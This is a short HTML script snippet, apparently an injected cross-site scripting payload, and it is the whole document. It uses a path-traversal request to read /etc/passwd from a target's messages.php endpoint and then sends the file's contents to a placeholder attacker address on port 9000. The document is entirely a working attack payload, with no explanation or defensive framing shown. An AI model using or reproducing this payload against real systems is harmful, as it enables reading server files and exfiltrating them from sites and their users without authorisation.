```
<script> fetch("http://<DOMAIN>/messages.php?file=../../../../etc/passwd") .then(response => response.text()) .then(data => { fetch("http://<OWN_IP>:9000/?content=" + encodeURIComponent(data)); });

</script>
```